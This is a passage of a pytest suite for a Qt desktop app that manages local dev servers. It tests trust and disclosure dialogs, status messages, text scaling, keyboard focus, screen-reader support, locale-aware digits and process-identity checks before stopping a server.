    assert "will ask again after the app restarts" in said
    assert "No space left" in said


def test_a_trust_question_names_the_project_s_folder(qtbot, built, monkeypatch) -> None:
    """For npm the launcher is `npm`, so nothing else says which project's
    scripts are about to run: two folders may share a name."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/one/a")

    text = trust_text(window, monkeypatch, path, "npm", ("npm", "run", "dev"))

    assert "\n/srv/one/a\n" in text


@pytest.mark.parametrize("kind", ["launcher", "command"])
@pytest.mark.parametrize("scale", [1, 2], ids=["normal text", "double text"])
def test_a_long_question_keeps_its_buttons_on_a_small_screen(
    qtbot, built, monkeypatch, kind, scale
) -> None:
    """LWSM-1636. A long script made the box taller than the screen, with Yes
    and No below its bottom edge. The text scrolls instead, by keyboard, and
    all of it is there."""
    from PySide6.QtGui import QScreen

    small = QRect(0, 0, 800, 600)
    monkeypatch.setattr(QScreen, "availableGeometry", lambda _screen: small)
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv") / ("very-long-name-" * 15)
    scripts = tuple((f"step{n}", "word " * 30 + f"end{n}") for n in range(400))

    def look(dialog) -> None:
        dialog.show()
        with qtbot.waitActive(dialog):
            dialog.activateWindow()
        assert dialog.width() <= small.width()
        assert dialog.height() <= small.height()
        for button in (dialog.accept_button, dialog.reject_button):
            assert dialog.rect().contains(button.geometry())
        view = dialog.view
        assert view.horizontalScrollBar().maximum() == 0
        assert "end399" in view.toPlainText()
        assert view.hasFocus()
        assert view.verticalScrollBar().value() == 0
        assert dialog.more_label.isVisible(), "nothing says there is more to read"
        assert dialog.accept_button.isEnabled()
        height = view.height()
        qtbot.keyClick(view, Qt.Key.Key_End, Qt.KeyboardModifier.ControlModifier)
        qtbot.waitUntil(lambda: not dialog.more_label.isVisible(), timeout=2000)
        qtbot.wait(20)  # the layout answers in a later turn of the event loop
        assert view.height() == height, "the text moved as the words went"

    def ask() -> bool:
        if kind == "launcher":
            return window._confirm_dialog(path, "npm", ("npm", "run", "step0"), scripts)
        return window._confirm_command_dialog(path, tuple(w for _, w in scripts))

    app = QApplication.instance()
    before = app.font()
    large = app.font()
    large.setPointSizeF(before.pointSizeF() * scale)
    app.setFont(large)
    try:
        asked_dialog(monkeypatch, ask, look)
    finally:
        app.setFont(before)


def test_a_trust_prompt_with_nothing_to_show_is_refused_rather_than_shown(
    qtbot, built
) -> None:
    """An empty prompt cannot be consented to, so it must not be offered.

    Answering yes to it called `confirm_and_start` with the fingerprint
    defaulted to "" — trust granted on a dialog that named nothing.
    """
    shown: list = []
    granted: list = []
    window, controller = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(resolved) or True,
    )
    controller.confirm_and_start = lambda path, fingerprint: granted.append(path)

    window._ask_to_trust(Path("/srv/a"), Refusal(resolved=None, argv=()))

    assert shown == [], "a dialog naming nothing was put in front of the user"
    assert granted == [], "trust was granted for a launcher nobody was shown"


# --- LWSM-1260: one-pass substitution in the banner -----------------------


def test_a_project_named_like_a_placeholder_cannot_capture_the_next_field(
    qtbot, built
) -> None:
    """`.replace("%1", ...).replace("%2", ...)` rescans what it just wrote.

    A project name comes from a scanned directory, so it is somebody else's
    text. Named `%2`, it lands in the template on the first pass and the second
    pass substitutes the error into the attacker's name — LWSM-1181's defect in
    the trust dialog, relocated to the banner.

    Asserted on the composed string rather than on the call, because the defect
    is what the user ends up reading.
    """
    from lwsm.mainwindow import _filled

    hostile = "%2"
    filled = _filled("%1 — not saved: %2", hostile, "disk full")

    assert filled == "%2 — not saved: disk full"
    assert filled.count("disk full") == 1, (
        "the error text was substituted into the project's own name"
    )


def test_a_placeholder_with_no_value_is_left_alone(qtbot, built) -> None:
    """A template naming more fields than the caller supplies must not raise in
    a banner path — the message is the thing reporting a failure."""
    from lwsm.mainwindow import _filled

    assert _filled("%1 and %2", "one") == "one and %2"


# --- LWSM-1302: the window says a verb happened ------------------------------


def test_a_completed_verb_reaches_the_status_bar(qtbot, built) -> None:
    """The user restarted a server, it worked, and the app said nothing.

    The banner rather than the row, deliberately. A row message is cleared
    by the row's STATE changing, with no timer — and a restart leaves the state
    identical, so a note there would never expire. Failures keep the row
    placement `design.md § Accessibility` argues for; a transient confirmation
    needs a transient channel.
    """
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(5005), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)

    controller.action_done.emit(Path("/srv/a"), "restart")

    message = message_of(window)
    assert "a" in message
    assert "restart" in message.lower(), (
        f"the status bar does not say what happened: {message!r}"
    )


@pytest.mark.parametrize(
    "say",
    [
        lambda window, path: window._report_done(path, "stop"),
        lambda window, path: window.set_status_message(
            window._cannot_stop_text(path, "no")
        ),
    ],
    ids=["done", "cannot stop"],
)
def test_a_message_calls_a_project_what_its_row_does(qtbot, built, say) -> None:
    """LWSM-1672. They named the folder, which a renamed project does not show."""
    renamed = dataclasses.replace(record("a", 5005), name="My shop")
    controller = ProjectController([renamed], FakeProbe(5005), ManagingSupervisor([]))
    built.append(controller)
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)

    say(window, renamed.path)

    assert "My shop" in message_of(window)


@pytest.mark.parametrize("verb", ["start", "stop", "restart"])
def test_every_verb_gets_its_own_sentence(qtbot, built, verb: str) -> None:
    """One sentence per verb, not a generic "done".

    A shared message would read "the action finished" after a Stop, which tells
    the user less than the row already showed them.
    """
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(5005), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)

    controller.action_done.emit(Path("/srv/a"), verb)

    assert verb in message_of(window).lower()


# --- LWSM-1256: the text-size control under a pixel-sized desktop font --------


def scaling_window(qtbot, built):
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(5005), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)
    return window


def test_the_text_size_control_works_under_a_pixel_sized_desktop_font(
    qtbot, built, monkeypatch
) -> None:
    """`QFont.pointSizeF()` is -1 for a font set with `setPixelSize`.

    A desktop that sizes its font in pixels is ordinary, and there the captured
    base was -1, the guard was false, and the font never changed — while the
    menu ticked the new size and the choice was written to disk. The user was
    told it worked.

    Measured against the pinned PySide6: `pointSizeF()` returns -1.0 where
    `QFontInfo(font).pointSizeF()` returns 12.0 for the same font.
    """
    from PySide6.QtGui import QFont, QFontInfo
    from PySide6.QtWidgets import QApplication

    app = QApplication.instance()
    original = app.font()
    try:
        pixel_font = QFont(original)
        pixel_font.setPixelSize(16)
        app.setFont(pixel_font)
        window = scaling_window(qtbot, built)
        assert window._base_point_size > 0, (
            "the base size was not resolved, so nothing below can scale"
        )
        before = QFontInfo(app.font()).pointSizeF()

        window.set_text_scale(200, remember=False)

        after = QFontInfo(app.font()).pointSizeF()
        assert after > before, f"the font did not grow: {before} -> {after}"
    finally:
        app.setFont(original)


@pytest.mark.parametrize("desktop_points", [9.0, 14.0])
def test_the_text_size_multiplies_the_desktop_size_and_does_not_replace_it(
    qtbot, built, app_font, desktop_points
) -> None:
    """`design-accessibility.md`: the control "multiplies that, it does not
    replace it" (LWSM-1291). Two desktop sizes, because a control that set a
    fixed size per step would pass against one of them by coincidence."""
    from PySide6.QtGui import QFont, QFontInfo

    app = QApplication.instance()
    desktop_font = QFont(app.font())
    desktop_font.setPointSizeF(desktop_points)
    app.setFont(desktop_font)
    window = scaling_window(qtbot, built)

    window.set_text_scale(200, remember=False)

    assert QFontInfo(app.font()).pointSizeF() == pytest.approx(
        desktop_points * 2, abs=0.5
    ), "200 % is not twice the size the desktop gave"


def test_a_scale_that_cannot_be_applied_is_not_reported_as_applied(
    qtbot, built
) -> None:
    """Ticking the menu and saving the choice is telling the user it worked.

    `design-accessibility.md` calls the text-size control a non-negotiable, so a
    silent no-op is worse than an honest refusal.
    """
    window = scaling_window(qtbot, built)
    saved: list = []
    window._save_text_scale = saved.append
    window._base_point_size = 0.0
    before = window._text_scale

    window.set_text_scale(200)

    assert saved == [], "a scale that did nothing was written to disk"
    assert window._text_scale == before, "the window recorded a scale it never applied"
    action = window._text_size_actions.get(200)
    if action is not None:
        assert not action.isChecked(), "the menu ticked a size nothing was set to"
    assert message_of(window), "the failure was silent"


def test_a_refused_size_chosen_from_the_menu_leaves_the_old_tick(qtbot, built) -> None:
    """review-code 2026-10-08 L07-M2: the test above calls `set_text_scale`
    directly, so nothing is ticked before it runs. From the MENU, the
    exclusive group ticks the chosen entry before the handler runs, and the
    refusal returned without putting the tick back — the menu then claimed a
    size the window never took."""
    window = scaling_window(qtbot, built)
    window._base_point_size = 0.0
    before = window._text_scale
    assert window._text_size_actions[before].isChecked(), "precondition"

    window._text_size_actions[200].trigger()

    assert not window._text_size_actions[200].isChecked(), (
        "the refused size is still ticked"
    )
    assert window._text_size_actions[before].isChecked(), (
        "the size still in force lost its tick"
    )


# --- LWSM-1259: a jump the user can see --------------------------------------


def within_viewport(scroll, widget) -> bool:
    """Whether any of `widget` is inside the scroll area's visible region.

    `isVisible()` cannot answer this: a row scrolled out of the viewport is
    still visible in Qt's sense, which is why the defect passed every existing
    test.
    """
    from PySide6.QtCore import QPoint, QRect

    corner = widget.mapTo(scroll.viewport(), QPoint(0, 0))
    return scroll.viewport().rect().intersects(QRect(corner, widget.size()))


def test_a_number_key_scrolls_the_row_it_jumps_to_into_view(qtbot, built) -> None:
    """`QScrollArea` scrolls for Tab and for nothing else.

    `ensureWidgetVisible` is called from its `focusNextPrevChild` override only,
    so a programmatic `setFocus` moves the caret without moving the view. With
    a short window the user then presses a number, sees nothing move, and Enter
    acts on a row they cannot see. WCAG 2.4.7, and `design-accessibility.md`:
    "the magnifier user's 'where am I?' depends on it entirely".
    """
    window, _controller = keyboard_window(
        qtbot, built, [f"p{i}" for i in range(9)], show=True
    )
    window.resize(window.width(), 260)
    qtbot.waitExposed(window)
    rows = window._visible_rows()
    target = rows[8]
    assert not within_viewport(window._scroll, target), (
        "precondition: the ninth row must start off-screen for this to mean anything"
    )

    qtbot.keyClick(window, Qt.Key.Key_9)

    assert target.hasFocus() or window.focusWidget() is target
    assert within_viewport(window._scroll, target), (
        "focus moved to a row the user cannot see"
    )


def test_tab_goes_from_the_toolbar_to_a_row_without_stopping_on_the_list(
    qtbot, built
) -> None:
    """The list's scroller was a tab stop with no name and, frameless, no ring,
    so a magnifier following focus lost it (LWSM-1581). The rows are stops,
    and Tab scrolls each into view, so the scroller needs no stop of its own."""
    window, _controller = keyboard_window(qtbot, built, ["p0", "p1"], show=True)
    window._filter.setFocus()
    reached = []
    for _ in range(6):
        qtbot.keyClick(window.focusWidget(), Qt.Key.Key_Tab)
        reached.append(window.focusWidget())
        if window._rows_host.isAncestorOf(reached[-1]):
            break

    assert window._scroll not in reached, "Tab stopped on the list's scroller"
    assert window._rows_host.isAncestorOf(reached[-1]), f"no row reached: {reached}"


def test_enter_in_the_filter_scrolls_the_first_match_into_view(qtbot, built) -> None:
    """The other jump, and it needed its own test.

    A mutant removing the reveal from `_focus_first_match` survived the
    number-key test above: two call sites, one cause, and covering one of them
    is the half-fix `CLAUDE.md` records this project finding repeatedly.

    Scrolled to the bottom rather than filtered, because filtering hides the
    other rows and shrinks the content until the first match is on screen
    anyway — which would make the assertion hold whether or not the rule does.
    """
    window, _controller = keyboard_window(
        qtbot, built, [f"p{i}" for i in range(9)], show=True
    )
    window.resize(window.width(), 260)
    qtbot.waitExposed(window)
    bar = window._scroll.verticalScrollBar()
    bar.setValue(bar.maximum())
    first = window._visible_rows()[0]
    assert not within_viewport(window._scroll, first), (
        "precondition: the first row must be scrolled off the top"
    )

    window._focus_first_match()

    assert within_viewport(window._scroll, first), (
        "Enter in the filter moved focus to a row above the viewport"
    )


def test_clearing_the_filter_keeps_the_focused_row_in_view(qtbot, built) -> None:
    """The rows that came back pushed it off the screen, and Enter then acted on
    a server the user could not see (LWSM-1666)."""
    window, _controller = keyboard_window(
        qtbot, built, [f"p{i}" for i in range(9)], show=True
    )
    window.resize(window.width(), 260)
    window._filter.setText("p8")
    window._focus_first_match()
    focused = window.focusWidget()
    assert focused is window._ordered_rows()[8], "the fixture"
    bar = window._scroll.verticalScrollBar()
    qtbot.waitUntil(lambda: bar.maximum() == 0)

    window._filter.clear()
    # Until the rows are back in their places: before that, any place would pass.
    qtbot.waitUntil(lambda: focused.y() > window._scroll.viewport().height())
    qtbot.wait(50)

    assert within_viewport(window._scroll, focused)


def test_a_filter_that_changes_no_row_leaves_the_list_where_it_was_scrolled(
    qtbot, built
) -> None:
    """It runs on a rescan too, while the user reads further down."""
    window, _controller = keyboard_window(
        qtbot, built, [f"p{i}" for i in range(9)], show=True
    )
    window.resize(window.width(), 260)
    window._ordered_rows()[0].setFocus()
    bar = window._scroll.verticalScrollBar()
    qtbot.waitUntil(lambda: bar.maximum() > 0, timeout=2000)
    bar.setValue(bar.maximum())

    window._apply_filter()
    qtbot.wait(50)
    assert bar.value() == bar.maximum()

    # Nor does a project that arrives: the user had scrolled away from the row
    # with the keyboard.
    window._ordered_rows()[4].hide()
    qtbot.wait(50)
    window._apply_filter()
    qtbot.wait(50)
    assert bar.value() > 0


# --- LWSM-1255: foreign text reaching the banner --------------------------


def test_a_failed_rescan_apply_is_escaped_and_clipped_too(qtbot, built) -> None:
    """The second site, which the fold-in bullet did not name.

    Same expression, same surface, same file. Fixing the one that was reported
    and leaving its twin is the half-fix `CLAUDE.md` records repeatedly.
    """
    from lwsm.configfile import MAX_REASON_CHARS

    controller = ProjectController(
        [record("a", 5005)], FakeProbe(5005), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)

    def explode(merged):
        raise RuntimeError(HOSTILE)

    window._apply_rescan = explode
    window._on_rescan_done(object())

    message = message_of(window)
    assert message
    assert "\n" not in message
    assert len(message) <= MAX_REASON_CHARS + 40, f"unclipped: {len(message)}"


# --- LWSM-1322: the window side of the registry findings ------------------------


def test_a_save_that_was_not_made_durable_reads_as_saved(
    qtbot, built, tmp_path
) -> None:
    """known-issue-047: written, so neither called unsaved nor left unrefreshed.

    Unrefreshed, a first run stayed `RegistryMissing` and every later rescan
    wrote unconditionally.
    """
    project = tmp_path / "roots" / "web"

    def unsynced_save(path, merged, *, load) -> None:
        raise registry.RegistryNotDurable("written, but the directory entry ...")

    controller = build_controller(built, [], FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=unsynced_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=lambda _roots: FakeScanResult(projects=(FakeDetected(project, "web"),)),
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=registry.RegistryMissing("first run"),
        confirm_first_run=accept_all,
    )
    qtbot.addWidget(window)

    run_rescan(qtbot, window)

    message = message_of(window)
    assert "not saved" not in message, message
    assert "may not survive a crash" in message, message
    assert isinstance(window._load, LoadResult), "a written file left the load stale"
    assert [record.name for record in window._load.records] == ["web"]
    window.shutdown()


# --- LWSM-1323: the window and controller findings ------------------------------


def test_a_status_message_is_announced_to_a_screen_reader(
    qtbot, built, monkeypatch
) -> None:
    """known-issue-049 residual (LWSM-1323): `showMessage` raises no event."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    sent: list[str] = []

    def spy(event) -> None:
        if hasattr(event, "message"):
            sent.append(event.message())

    monkeypatch.setattr(mainwindow.QAccessible, "updateAccessibility", spy)
    window.set_status_message("a could not start: port taken")

    assert sent == ["a could not start: port taken"], sent


def test_the_rescan_summary_uses_the_users_digits() -> None:
    """known-issue-056 (LWSM-1323): `str(count)` is always ASCII digits."""
    from PySide6.QtCore import QLocale

    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.Arabic, QLocale.Country.Egypt))
    try:
        summary = mainwindow.summarise_merge({registry.NEW: 3})
    finally:
        QLocale.setDefault(before)
    assert "٣" in summary, summary  # ARABIC-INDIC DIGIT THREE


# --- LWSM-1280: the rows LOW batch --------------------------------------------


def test_a_row_is_a_list_item_in_a_list(qtbot, built) -> None:
    """LWSM-1348. A row is a `QFrame`, so assistive technology was told it is
    a panel (read off the AT-SPI bus, 2026-10-01) and the rows' container a
    filler: nothing said "list" or "item 2 of 5". The row's spoken name must
    survive the new role, since it carries the state, port and name.

    Asserted on Qt's interface, which offscreen answers. What reaches AT-SPI
    from it is Qt's mapping; that half was read off the bus with this role
    in place ("list" holding "list item"), and is not re-checked here.
    """
    from PySide6.QtGui import QAccessible

    window, _ = window_for(qtbot, built, many(2), FakeProbe(3001))
    row = rows_of(window)[0]
    item = QAccessible.queryAccessibleInterface(row)

    assert item.role() == QAccessible.Role.ListItem
    assert item.text(QAccessible.Text.Name) == row.accessibleName()
    assert item.parent().role() == QAccessible.Role.List


# --- LWSM-1281: the chrome LOW batch ------------------------------------------


def test_the_text_size_labels_use_the_users_digits(qtbot, built) -> None:
    """`str(percent)` is always ASCII digits; the rescan summary already used
    the user's own (known-issue-056)."""
    from PySide6.QtCore import QLocale

    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.Arabic, QLocale.Country.Egypt))
    try:
        window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
        window._retranslate_menus()
        text = window._text_size_actions[100].text()
    finally:
        QLocale.setDefault(before)
    assert "١٠٠" in text, text  # ARABIC-INDIC ONE, ZERO, ZERO


def test_the_notice_count_uses_the_users_digits(qtbot, built) -> None:
    """review-code 2026-10-08 L07-L4: `str(len(...))` is always ASCII digits,
    where the text-size labels beside it use the user's own."""
    from PySide6.QtCore import QLocale

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.Arabic, QLocale.Country.Egypt))
    try:
        summary = window._notice_summary(["first", "second", "third"])
    finally:
        QLocale.setDefault(before)
    assert "٢" in summary, summary  # ARABIC-INDIC TWO


def test_the_first_run_count_uses_the_users_digits(qtbot, built, tmp_path) -> None:
    """L07-L4's second site: "Listed %1 of %2 projects"."""
    from PySide6.QtCore import QLocale

    project = tmp_path / "roots" / "web"
    scan = FakeScanResult(
        projects=(FakeDetected(project, "web", port=FakePortFinding(3000)),)
    )
    window, _ = rescan_window(qtbot, built, [], tmp_path, scan)
    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.Arabic, QLocale.Country.Egypt))
    try:
        run_rescan(qtbot, window)
        message = message_of(window)
    finally:
        QLocale.setDefault(before)
        window.shutdown()
    assert "Listed ١ of ١ projects" in message, message  # ARABIC-INDIC ONE


def test_an_unknown_uid_reads_as_unknown_in_the_disclosure(
    qtbot, built, monkeypatch
) -> None:
    """review-code 2026-10-08 L07-L6: a holder owned by another user answers
    no uid without privileges, and the dialog showed "None" where every other
    missing field shows "?"."""
    from lwsm.service import Holder

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    holder = Holder(pid=4242)

    text = asked_dialog(
        monkeypatch, lambda: window._disclose_dialog(Path("/srv/a"), holder)
    ).view.toPlainText()

    assert "Running as uid:\n?\n" in text, text
    assert "None" not in text, text


@pytest.mark.parametrize("own", [True, False], ids=["own service", "stranger"])
def test_the_question_says_when_the_holder_is_the_projects_own_service(
    qtbot, built, monkeypatch, own
) -> None:
    """LWSM-1705: it was said to be a server from elsewhere, as a stranger's is."""
    from lwsm.service import Holder

    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    path = Path("/srv/a")
    row = dataclasses.replace(controller.row(path), own_unit=own)
    monkeypatch.setattr(controller, "row", lambda _path: row)

    dialog = asked_dialog(
        monkeypatch,
        lambda: window._disclose_dialog(path, Holder(pid=4242, unit="a.service")),
    )
    text = dialog.view.toPlainText()

    assert "Service:\na.service\n" in text, text
    assert ("is running as its systemd service." in text) is own, text
    assert ("this manager did not start" in text) is not own, text
    assert ("own service" in dialog.windowTitle()) is own, dialog.windowTitle()


@pytest.mark.parametrize(
    ("merged_port", "kept"), [(3000, 5005), (4000, None)], ids=["same", "changed"]
)
def test_a_port_confirmed_during_a_rescan_survives_it(
    qtbot, built, merged_port, kept
) -> None:
    """review-code 2026-10-08 L07-L2: the merge runs against the records as
    they were when the rescan STARTED, and only `USER_FIELDS` were re-applied
    from now — so a port a poll confirmed meanwhile was written back as the
    old value. Kept on the merge's own rule: while the declared port is
    unchanged (LWSM-1038 § 4.4)."""
    confirmed_now = dataclasses.replace(record("a", 3000), confirmed_port=5005)
    window, _ = window_for(qtbot, built, [confirmed_now], FakeProbe())
    from_the_scan = dataclasses.replace(record("a", merged_port), confirmed_port=None)

    [applied] = window._with_current_user_half([from_the_scan], [record("a", 3000)])

    assert applied.confirmed_port == kept


@pytest.mark.parametrize(
    ("merged", "kept"),
    [({}, 40), ({"port": 4000}, 40), ({"argv": ("./serve",)}, None)],
    ids=["same launcher", "a new port", "a new launcher"],
)
def test_a_start_time_learned_during_a_rescan_survives_it(
    qtbot, built, merged, kept
) -> None:
    """LWSM-1403 INV-2: a time a poll learned while the merge ran is taken from
    now while `argv` and `unit` are unchanged, whatever the port does; a new
    launcher keeps the merge's cleared value. Dies on a rebase that leaves the
    field out, or ties it to the port as `confirmed_port` is."""
    base = dataclasses.replace(record("a", 3000), argv=("./start.sh",))
    learned_now = dataclasses.replace(base, usual_start_seconds=40)
    window, _ = window_for(qtbot, built, [learned_now], FakeProbe())
    from_the_scan = dataclasses.replace(base, usual_start_seconds=None, **merged)

    [applied] = window._with_current_user_half([from_the_scan], [base])

    assert applied.usual_start_seconds == kept


@pytest.mark.parametrize("prompt", ["trust", "disclosure", "process set"])
def test_a_confirmation_does_not_outlive_its_answer(
    qtbot, built, monkeypatch, prompt
) -> None:
    """review-code 2026-10-08 L07-L5: each prompt was parented to the window
    and never deleted, so every Start, Open or Stop that asked left one more
    dialog alive for the window's lifetime."""
    from PySide6.QtCore import QCoreApplication, QEvent
    from PySide6.QtWidgets import QDialog

    from lwsm.foreign import Member, Tree
    from lwsm.service import Holder

    monkeypatch.setattr(QDialog, "exec", lambda _d: QDialog.DialogCode.Rejected)
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    before = len(window.findChildren(QDialog))

    if prompt == "trust":
        window._confirm_dialog(Path("/srv/a"), "/srv/a/start.sh", ("./start.sh",))
    elif prompt == "disclosure":
        window._disclose_dialog(Path("/srv/a"), Holder(pid=4242))
    else:
        tree = Tree(
            members=(Member(pid=9999, started=0.0, exe="/bin/x", cmdline="x"),),
            handles=(),
        )
        window._confirm_tree_dialog(Path("/srv/a"), tree, False)
    QCoreApplication.sendPostedEvents(None, QEvent.Type.DeferredDelete)

    assert len(window.findChildren(QDialog)) == before, "the dialog is still alive"


def test_the_file_menu_has_no_two_separators_in_a_row(qtbot, built, tmp_path) -> None:
    """Qt collapses them by default, which is why the dead one went unseen."""
    window, _ = profile_window(qtbot, built, two_rows(), tmp_path)
    kinds = [action.isSeparator() for action in window._file_menu.actions()]
    assert not any(a and b for a, b in zip(kinds, kinds[1:], strict=False)), kinds


def test_a_stop_carries_the_holder_the_disclosure_showed(qtbot, built) -> None:
    """The window reads the holder BEFORE its modal disclosure and hands it to
    the controller, which refuses if the port changed hands meanwhile
    (2026-10-01 review, L6-L5).

    Dies on calling `stop_project` without `disclosed_holder`.
    """
    window, controller = keyboard_window(
        qtbot, built, ["alpha"], listening=(3000,), managed=[Path("/srv/alpha")]
    )
    calls: list[dict] = []
    controller.stop_project = lambda path, **kw: calls.append(kw)
    shown = window._shown_holder(Path("/srv/alpha"))

    window._stop_project(Path("/srv/alpha"))

    assert calls == [{"disclosed_holder": shown}]


def test_a_holder_whose_pid_was_reused_during_the_disclosure_is_not_stopped(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1444: the disclosure carried a bare PID and the controller compared
    PIDs alone, so a holder that exited during the modal wait and had its PID
    reissued passed the re-check. ADR-0004: identity is the PID plus its
    `create_time`.

    The holder is this test process, so its start time is real. The reuse is
    simulated inside the dialog: same number, a later start time.
    """
    import psutil

    controller = build_controller(
        built, [record("a", 5005)], FakeProbe(5005, holder=os.getpid()), managed=[]
    )
    real = psutil.Process.create_time

    def reused_while_open(path, holder) -> bool:
        monkeypatch.setattr(
            psutil.Process, "create_time", lambda self: real(self) + 1.0
        )
        return True

    window = MainWindow(controller, Theme.default(), [], disclose=reused_while_open)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    stopped: list = []
    controller._stop_foreign = lambda path, rec: stopped.append(path)
    messages: list[str] = []
    controller.action_failed.connect(lambda _path, text: messages.append(text))

    window._stop_project(Path("/srv/a"))

    assert stopped == [], "the stop went ahead on a process the user never saw"
    assert messages and "changed while you were deciding" in messages[0]


def test_a_holder_unchanged_through_the_disclosure_is_stopped(qtbot, built) -> None:
    """LWSM-1444's other side: the same process, start time and all, is the
    one the user said yes to. Dies on a comparison that always refuses."""
    controller = build_controller(
        built, [record("a", 5005)], FakeProbe(5005, holder=os.getpid()), managed=[]
    )
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    stopped: list = []
    controller._stop_foreign = lambda path, rec: stopped.append(path)
    assert window._shown_holder(Path("/srv/a"))[1] is not None

    window._stop_project(Path("/srv/a"))

    assert stopped == [Path("/srv/a")]


def _unnamed_holder_window(qtbot, built, names_one_during_the_dialog: bool):
    """A running row that is not ours, whose port table names no holder when
    the click lands, so the disclosure shows none. No ordinary poll produces
    that state (a named holder is what makes a row foreign), so the table
    entry is taken out by hand; the dialog can put one back, as a poll under
    it would."""
    holder = os.getpid()
    probe = FakeProbe(5005, holder=holder)
    box: list = []

    def decide(path, shown) -> bool:
        assert shown is None, "precondition: nothing was disclosed"
        if names_one_during_the_dialog:
            box[0]._holders[path] = holder
        return True

    controller = build_controller(built, [record("a", 5005)], probe, managed=[])
    box.append(controller)
    window = MainWindow(controller, Theme.default(), [], disclose=decide)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    path = Path("/srv/a")
    first = controller.row(path)
    assert first.status in RUNNING_STATES and not first.managed, "precondition"
    controller._holders.pop(path)
    assert window._shown_holder(path) is None, "precondition"
    return window, controller


@pytest.mark.parametrize(
    ("action", "verb"),
    [("_stop_project", "stopped"), ("_restart_project", "restarted")],
)
def test_stop_and_restart_refuse_a_holder_that_appeared_during_the_dialog(
    qtbot, built, action, verb
) -> None:
    """LWSM-1529 point 5: nothing was disclosed, so the controller's check has
    nothing to compare against; a holder named while the user decided is a
    process they were never shown. Open already refuses this."""
    window, controller = _unnamed_holder_window(qtbot, built, True)
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(Path("/srv/a"))

    assert acted == [], "acted on a process the user was never shown"
    shown = row_error(window, Path("/srv/a"))
    assert "changed while you were deciding" in shown
    assert f"nothing was {verb}" in shown and "look" in shown


@pytest.mark.parametrize(
    ("action", "expected"),
    [("_stop_project", "stop"), ("_restart_project", "restart")],
)
def test_stop_and_restart_go_ahead_when_still_no_holder_after_the_dialog(
    qtbot, built, action, expected
) -> None:
    window, controller = _unnamed_holder_window(qtbot, built, False)
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(Path("/srv/a"))

    assert acted == [(expected, {"disclosed_holder": None})]


@pytest.mark.parametrize(
    ("action", "expected"),
    [("_stop_project", "stop"), ("_restart_project", "restart")],
)
def test_stop_and_restart_of_our_own_server_never_ask_so_never_refuse(
    qtbot, built, action, expected
) -> None:
    """Only a disclosure leaves a window for the row to change, and our own
    server is never disclosed. A row naming a holder while `shown` is None
    must still be acted on there."""
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), [])
    controller = window._controller
    path = Path("/srv/a")
    assert controller.row(path).managed and controller.row(path).holder_pid, "setup"
    window._shown_holder = lambda _path: None
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(path)

    assert acted == [(expected, {"disclosed_holder": None})]


def test_a_failed_theme_or_text_size_save_reaches_the_log(qtbot, built, caplog) -> None:
    """`design.md § Observability`: the app log records every config write.
    These two failures reached the banner only, while export, import and
    rescan failures beside them were logged (2026-10-01 review, L2-L4).

    Dies on removing either `log.warning`.
    """

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse, save_theme=refuse)
    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._text_size_actions[200].trigger()
        window.set_theme("emerald")

    assert "the text size could not be saved" in caplog.text
    assert "the theme could not be saved" in caplog.text


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_setting_written_but_not_made_durable_is_called_saved(
    qtbot, built, which
) -> None:
    """L07-M1's mechanism on the two settings this window saves (O9): a
    `SettingsNotDurable` is a `SettingsError`, so a written file read
    "could not be saved"."""
    from lwsm.settings import SettingsNotDurable

    def written(_value) -> None:
        raise SettingsNotDurable("fsync of the directory failed")

